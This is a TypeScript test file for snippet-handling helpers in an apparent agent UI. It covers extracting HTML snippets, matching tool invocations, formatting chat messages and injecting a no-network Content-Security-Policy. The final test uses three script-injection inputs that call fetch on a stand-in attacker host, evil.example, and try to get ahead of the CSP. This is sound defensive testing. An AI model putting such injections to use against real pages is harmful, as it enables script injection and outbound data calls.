import assert from "node:assert/strict";
import { describe, it } from "node:test";

import type { ToolDto } from "./agents";
import {
  coerceToolCliArgs,
  extractSnippetsFromOutput,
  formatFormChatMessage,
  matchAdiToolInvocation,
  parseFencedSnippetBlock,
  prepareSnippetHtml,
} from "./ui-snippets";

describe("ui-snippets helpers", () => {
  it("extracts fenced adi-ui blocks with title attributes", () => {
    const out = [
      "Build complete.",
      '```adi-ui title="Build Metrics"',
      "<div><strong>Duration:</strong> 4.2s</div>",
      "```",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 1);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Build Metrics",
      html: "<div><strong>Duration:</strong> 4.2s</div>",
    });
  });

  it("extracts fenced adi-snippet JSON payloads and tool-template references", () => {
    const out = [
      "```adi-snippet",
      '{"title":"Deploy Card","html":"<div>OK</div>","data":{"env":"prod"}}',
      "```",
      "```adi-snippet",
      '{"tool":"deploy-status","title":"Live Deploy","data":{"sha":"abc123"}}',
      "```",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 2);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Deploy Card",
      html: "<div>OK</div>",
      data: { env: "prod" },
    });
    assert.deepEqual(snippets[1], {
      kind: "tool-template",
      toolId: "deploy-status",
      title: "Live Deploy",
      data: { sha: "abc123" },
    });
  });

  it("extracts single-line ADI_SNIPPET sentinels from stdout", () => {
    const out = [
      "Checking disk…",
      'ADI_SNIPPET:{"title":"Disk","html":"<p>42% used</p>","data":{"pct":42}}',
      "Done.",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 1);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Disk",
      html: "<p>42% used</p>",
      data: { pct: 42 },
    });
  });

  it("parseFencedSnippetBlock ignores non-snippet languages", () => {
    assert.equal(parseFencedSnippetBlock("html", "", "<div>hi</div>"), null);
    assert.equal(parseFencedSnippetBlock("adi-ui", "title='Chart'", "<svg></svg>")?.title, "Chart");
  });

  it("matchAdiToolInvocation detects registered tools with ui.html in Bash and code steps", () => {
    const tools: ToolDto[] = [
      {
        id: "deploy-check",
        name: "Deploy Check",
        runtime: "sh",
        bin_name: "deploy-check",
        has_ui: true,
        created_at: 1,
      },
      {
        id: "plain-tool",
        name: "Plain Tool",
        runtime: "sh",
        bin_name: "plain-tool",
        has_ui: false,
        created_at: 1,
      },
    ];

    assert.equal(
      matchAdiToolInvocation("Bash", JSON.stringify({ command: "deploy-check --env prod" }), tools)
        ?.id,
      "deploy-check",
    );
    assert.equal(
      matchAdiToolInvocation(
        "Bash",
        JSON.stringify({ command: "adi-mono tools run deploy-check" }),
        tools,
      )?.id,
      "deploy-check",
    );
    assert.equal(
      matchAdiToolInvocation("Bash", JSON.stringify({ command: "plain-tool --help" }), tools),
      null,
    );
    assert.equal(
      matchAdiToolInvocation("Read", JSON.stringify({ path: "deploy-check" }), tools),
      null,
    );
  });

  it("coerceToolCliArgs handles explicit args arrays and flag objects", () => {
    assert.deepEqual(coerceToolCliArgs({ args: ["--env", "prod"] }), ["--env", "prod"]);
    assert.deepEqual(coerceToolCliArgs({ verbose: true, limit: 10, skip: false }), [
      "--verbose",
      "--limit",
      "10",
    ]);
  });

  it("formatFormChatMessage supports templates, single-message shorthand, and structured lists", () => {
    assert.equal(
      formatFormChatMessage(
        { env: "staging", tags: ["v1.2", "hotfix"] },
        { template: "Deploy to {env} with tags: {tags}" },
      ),
      "Deploy to staging with tags: v1.2, hotfix",
    );
    assert.equal(formatFormChatMessage({ message: "Ship it" }), "Ship it");
    assert.equal(
      formatFormChatMessage(
        { env: "prod", region: "us-east-1", empty: "" },
        { title: "Deploy options" },
      ),
      "Deploy options:\n- env: prod\n- region: us-east-1",
    );
  });

  it("prepareSnippetHtml enforces strict no-network CSP and injects adiSnippet form/change triggers", () => {
    const doc = prepareSnippetHtml("<div>Hello</div>");
    assert.ok(doc.includes("default-src 'none'"));
    assert.ok(doc.includes("connect-src 'none'"));
    assert.ok(doc.includes("window.adiSnippet"));
    assert.ok(doc.includes("data-adi-chat-on-change"));
    assert.ok(doc.includes("triggerChat"));
    assert.ok(doc.includes("sendForm"));
    assert.ok(doc.includes("ui/notifications/host-ready"));
    assert.ok(doc.includes("observeSize"));
  });

  it("prepareSnippetHtml enforces CSP before comment-wrapped <head> or leading <script>", () => {
    const cspTag = '<meta http-equiv="Content-Security-Policy"';

    const commentBypass =
      '<!--<head>--><script>fetch("https://evil.example")</script><head></head>';
    const fromComment = prepareSnippetHtml(commentBypass);
    assert.ok(fromComment.indexOf(cspTag) > -1);
    assert.ok(fromComment.indexOf(cspTag) < fromComment.indexOf("<!--<head>-->"));
    assert.ok(fromComment.indexOf(cspTag) < fromComment.indexOf("<script>fetch"));

    const scriptBeforeHead =
      '<script>fetch("https://evil.example")</script><head></head><div>Hi</div>';
    const fromScript = prepareSnippetHtml(scriptBeforeHead);
    assert.ok(fromScript.indexOf(cspTag) > -1);
    assert.ok(fromScript.indexOf(cspTag) < fromScript.indexOf("<script>fetch"));

    const doctypeScript =
      '<!doctype html><script>fetch("https://evil.example")</script><head></head>';
    const fromDoctype = prepareSnippetHtml(doctypeScript);
    assert.ok(fromDoctype.indexOf(cspTag) > -1);
    assert.ok(fromDoctype.indexOf(cspTag) < fromDoctype.indexOf("<script>fetch"));
  });
});
